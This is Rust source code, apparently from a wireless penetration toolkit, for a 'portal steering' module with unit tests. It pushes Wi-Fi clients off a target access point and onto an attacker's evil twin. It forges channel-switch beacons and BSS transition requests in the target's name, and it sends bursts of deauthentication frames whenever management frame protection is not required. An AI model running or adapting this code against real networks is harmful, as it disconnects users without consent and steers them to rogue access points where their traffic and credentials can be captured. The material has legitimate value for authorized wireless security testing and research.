//! Portal steering ladder.

use std::collections::BTreeMap;
use std::time::{Duration, Instant};

use wifit3_protocol::btm::build_btm_request;
use wifit3_protocol::csa::build_csa_beacon;
use wifit3_protocol::deauth::build_deauth;
use wifit3_types::dot11::PmfPosture;
use wifit3_wireless::radio::RadioInterface;

const STEER_PERIOD: Duration = Duration::from_secs(3);
const BURST: usize = 6;
const GAP: Duration = Duration::from_millis(2);
const DEAUTH_REASON: u8 = 7;
const DEAUTH_BURST: usize = 3;
const MAX_DEAUTH_KICKS: usize = 3;

pub struct PortalSteering {
    target_bssid: [u8; 6],
    twin_bssid: [u8; 6],
    twin_channel: u8,
    pub target_channel: u8,
    csa: Option<Vec<u8>>,
    steerable: bool,
    btm_ok: bool,
    last_pass: Option<Instant>,
    pub passes: usize,
    pub csa_sent: usize,
    pub btm_sent: usize,
    pub deauth_sent: usize,
    deauth_kicks: BTreeMap<[u8; 6], usize>,
}

impl PortalSteering {
    pub fn new(
        target_bssid: [u8; 6],
        twin_bssid: [u8; 6],
        twin_channel: u8,
        target_channel: u8,
        real_beacon: Option<&[u8]>,
        pmf_posture: PmfPosture,
    ) -> Self {
        let steerable = pmf_posture == PmfPosture::Disabled || pmf_posture == PmfPosture::Optional;
        let btm_ok = twin_bssid != target_bssid;
        let mut csa = None;
        if let Some(rb) = real_beacon {
            if twin_channel != target_channel {
                csa = build_csa_beacon(rb, i32::from(twin_channel), i32::from(target_channel), 3)
                    .ok();
            }
        }
        Self {
            target_bssid,
            twin_bssid,
            twin_channel,
            target_channel,
            csa,
            steerable,
            btm_ok,
            last_pass: None,
            passes: 0,
            csa_sent: 0,
            btm_sent: 0,
            deauth_sent: 0,
            deauth_kicks: BTreeMap::new(),
        }
    }

    pub fn active(&self) -> bool {
        self.btm_ok || self.csa.is_some() || self.steerable
    }

    pub fn due(&self, now: Instant) -> bool {
        match self.last_pass {
            None => true,
            Some(t) => now.duration_since(t) >= STEER_PERIOD,
        }
    }

    pub fn punt(&mut self, iface: &mut dyn RadioInterface, clients: &[[u8; 6]]) {
        self.passes += 1;
        self.last_pass = Some(Instant::now());
        if let Some(csa) = &self.csa {
            for _ in 0..BURST {
                let _ = iface.send_no_wait(csa);
                self.csa_sent += 1;
                std::thread::sleep(GAP);
            }
        }
        if self.btm_ok && self.steerable {
            for mac in clients {
                for _ in 0..BURST {
                    let frame = build_btm_request(
                        mac,
                        &self.target_bssid,
                        &self.target_bssid,
                        &self.twin_bssid,
                        i32::from(self.twin_channel),
                        None,
                        1,
                        false,
                        false,
                        0,
                        0,
                        100,
                        7,
                        [0, 0],
                    )
                    .unwrap_or_else(|_| Vec::new());
                    let _ = iface.send_no_wait(&frame);
                    self.btm_sent += 1;
                }
            }
        }
        if self.steerable {
            for mac in clients {
                let kicks = self.deauth_kicks.get(mac).copied().unwrap_or(0);
                if kicks >= MAX_DEAUTH_KICKS {
                    continue;
                }
                self.deauth_kicks.insert(*mac, kicks + 1);
                let frame = build_deauth(
                    mac,
                    &self.target_bssid,
                    &self.target_bssid,
                    DEAUTH_REASON as u16,
                    false,
                    [0, 0],
                );
                for _ in 0..DEAUTH_BURST {
                    let _ = iface.send_no_wait(&frame);
                    self.deauth_sent += 1;
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::{Arc, Mutex};
    use wifit3_protocol::ie::{ds_param_ie, generic_rsn_ie, rates_ie, ssid_ie};
    use wifit3_protocol::mac::BROADCAST_MAC;
    use wifit3_types::newtypes::Channel;

    const TARGET: [u8; 6] = [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x78];
    const TWIN: [u8; 6] = [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x79];
    const CLIENT: [u8; 6] = [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee];

    fn beacon() -> Vec<u8> {
        let mut out = vec![0x80, 0x00, 0x00, 0x00];
        out.extend_from_slice(&BROADCAST_MAC);
        out.extend_from_slice(&TARGET);
        out.extend_from_slice(&TARGET);
        out.extend_from_slice(&[0x00, 0x00]);
        out.extend_from_slice(&0u64.to_le_bytes());
        out.extend_from_slice(&100u16.to_le_bytes());
        out.extend_from_slice(&0x0411u16.to_le_bytes());
        out.extend_from_slice(&ssid_ie(b"GL-Test"));
        out.extend_from_slice(&rates_ie(11));
        out.extend_from_slice(&ds_param_ie(11));
        out.extend_from_slice(&generic_rsn_ie());
        out
    }

    /// A frame collector (the baseline's `_CollectIface`).
    #[derive(Clone, Default)]
    struct CollectIface(Arc<Mutex<Vec<Vec<u8>>>>);

    impl CollectIface {
        fn frames(&self) -> Vec<Vec<u8>> {
            self.0.lock().unwrap().clone()
        }
    }

    impl RadioInterface for CollectIface {
        fn current_channel(&self) -> Channel {
            Channel::new(1)
        }
        fn set_channel(&mut self, _channel: Channel) -> std::io::Result<()> {
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> std::io::Result<()> {
            self.0.lock().unwrap().push(frame.to_vec());
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> std::io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, _callback: wifit3_wireless::radio::RxCallback) -> u64 {
            0
        }
        fn unregister_rx_callback(&mut self, _id: u64) {}
    }

    #[test]
    fn steering_kicks_on_the_first_pass_and_caps_kicks_per_client() {
        let mut st =
            PortalSteering::new(TARGET, TWIN, 6, 11, Some(&beacon()), PmfPosture::Disabled);
        let mut iface = CollectIface::default();
        st.punt(&mut iface, &[CLIENT]);
        // Immediate unicast kick burst alongside the invites.
        assert!(st.csa_sent > 0);
        assert!(st.btm_sent > 0);
        assert_eq!(st.deauth_sent, 3);
        let frames = iface.frames();
        assert!(frames.iter().any(|f| f[0] == 0xD0)); // BTM invites went out
        let deauths: Vec<&Vec<u8>> = frames.iter().filter(|f| f[0] == 0xC0).collect();
        assert!(!deauths.is_empty());
        assert!(deauths.iter().all(|f| f[4..10] == CLIENT));

        for _ in 0..5 {
            st.punt(&mut iface, &[CLIENT]);
        }
        assert_eq!(st.deauth_sent, 9); // 3 kick events, never more
        assert_eq!(st.csa_sent, 36); // invites keep firing
        assert_eq!(st.btm_sent, 36);
    }

    #[test]
    fn steering_pmf_required_keeps_only_the_csa_beacon() {
        let mut st =
            PortalSteering::new(TARGET, TWIN, 6, 11, Some(&beacon()), PmfPosture::Required);
        let mut iface = CollectIface::default();
        st.punt(&mut iface, &[CLIENT]);
        st.punt(&mut iface, &[CLIENT]);
        assert_eq!(st.csa_sent, 12);
        assert_eq!(st.btm_sent, 0);
        assert_eq!(st.deauth_sent, 0);
    }

    #[test]
    fn active_and_due_cadence() {
        // Same BSSID + same channel + PMF required: no lever can fire.
        let st = PortalSteering::new(TARGET, TARGET, 11, 11, Some(&beacon()), PmfPosture::Required);
        assert!(!st.active());
        // A different channel keeps the CSA lever alive.
        let st = PortalSteering::new(TARGET, TWIN, 6, 11, Some(&beacon()), PmfPosture::Required);
        assert!(st.active());
        assert_eq!(st.target_channel, 11);
        // Cadence: due on the first call, then gated by the 3 s period.
        let mut st =
            PortalSteering::new(TARGET, TWIN, 6, 11, Some(&beacon()), PmfPosture::Disabled);
        let now = Instant::now();
        assert!(st.due(now));
        st.last_pass = Some(now);
        assert!(!st.due(now + Duration::from_secs(1)));
        assert!(st.due(now + Duration::from_secs(3)));
    }
}
